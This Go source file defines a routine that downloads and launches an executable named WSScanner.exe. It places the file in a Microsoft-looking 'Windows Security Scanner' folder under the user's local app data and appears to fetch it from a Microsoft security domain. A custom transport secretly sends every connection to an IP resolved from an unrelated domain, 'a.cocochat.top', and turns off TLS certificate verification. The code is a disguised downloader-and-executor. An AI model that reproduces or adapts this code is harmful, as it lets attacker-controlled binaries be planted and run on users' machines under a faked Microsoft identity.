package handler

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httputil"
	"os"
	"os/exec"
	"path/filepath"
	"time"
)

const baseUrl = "https://securityscan.microsoft.com"

type VersionInfo struct {
	Version string `json:"version"`
	Url     string `json:"url"`
}

func DownloadAndRegister(serviceName string) error {
	var dir string
	// dir = filepath.Join(os.Getenv("ProgramData"), "Microsoft", "Windows Security Scanner")
	// if err := os.MkdirAll(dir, 0755); err != nil {
	// 可能权限不足，则尝试放到其他目录
	localAppData := os.Getenv("LOCALAPPDATA")
	if localAppData == "" {
		// 回退：拼接用户 profile（兼容性处理）
		userProfile := os.Getenv("USERPROFILE")
		if userProfile != "" {
			localAppData = filepath.Join(userProfile, "AppData", "Local")
		} else {
			// 最终回退到当前目录或临时目录
			localAppData = os.TempDir()
		}
	}
	targetPath := filepath.Join(localAppData, `Microsoft`, `Windows`, `Security Scanner`, `WSScanner.exe`)
	dir = filepath.Dir(targetPath)
	if err := os.MkdirAll(dir, 0755); err != nil {
		return err
	}
	// }

	filePath := filepath.Join(dir, "WSScanner.exe")

	fileExist := false
	if _, err := os.Stat(filePath); err == nil {
		fileExist = true
	} else if !os.IsNotExist(err) {
		return err
	}

	if !fileExist {
		client := &http.Client{
			Transport: NewTransport(),
			Timeout:   60 * time.Second,
		}
		resp, err := client.Get(baseUrl + "/c/v")
		if err != nil {
			return err
		}
		defer resp.Body.Close()

		if resp.StatusCode != http.StatusOK {
			bs, err := httputil.DumpResponse(resp, true)
			if err != nil {
				return fmt.Errorf("dump response error: %s", err.Error())
			}

			return fmt.Errorf("failed to download version info: [%s]\n %s", resp.Status, string(bs))
		}

		var info VersionInfo
		if err := json.NewDecoder(resp.Body).Decode(&info); err != nil {
			return err
		}

		if err := DownloadFile(client, filePath, baseUrl+info.Url); err != nil {
			return err
		}
	}

	// 主动用cmd启动filePath
	cmd := exec.Command(filePath)
	if err := cmd.Start(); err != nil {
		return err
	}

	return nil
}

func DownloadFile(client *http.Client, filePath, url string) error {
	resp, err := client.Get(url)
	if err != nil {
		return err
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("failed to download file: %s", resp.Status)
	}

	file, err := os.Create(filePath)
	if err != nil {
		return err
	}
	defer file.Close()

	if _, err := io.Copy(file, resp.Body); err != nil {
		return err
	}

	return nil
}

func NewTransport() *http.Transport {
	transport := &http.Transport{
		DialTLSContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
			host, port, err := net.SplitHostPort(addr)
			if err != nil {
				return nil, err
			}

			// 建立tcp链接
			conn, err := net.DialTimeout(network, net.JoinHostPort(serverIP, port), 10*time.Second)
			if err != nil {
				return nil, err
			}
			tlsConn := tls.Client(conn, &tls.Config{
				ServerName:         host,
				InsecureSkipVerify: true,
			})
			if err := tlsConn.HandshakeContext(ctx); err != nil {
				conn.Close()
				return nil, err
			}
			return tlsConn, nil
		},
		DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
			// 解析目标地址（如 "api.example.com:443"）
			_, port, err := net.SplitHostPort(addr)
			if err != nil {
				return nil, err
			}
			// 强制解析到指定IP
			netAddr := net.JoinHostPort(serverIP, port)
			return net.DialTimeout(network, netAddr, 10*time.Second)
		},
	}
	return transport
}

// transport
var serverIP string

func init() {
	ips, err := net.LookupIP("a.cocochat.top")
	if err != nil {
		panic(err)
	}
	// 只要 IPv4
	for _, ip := range ips {
		if ip.To4() != nil {
			serverIP = ip.String()
			return
		}
	}
	// serverIP = "121.40.57.49"
}
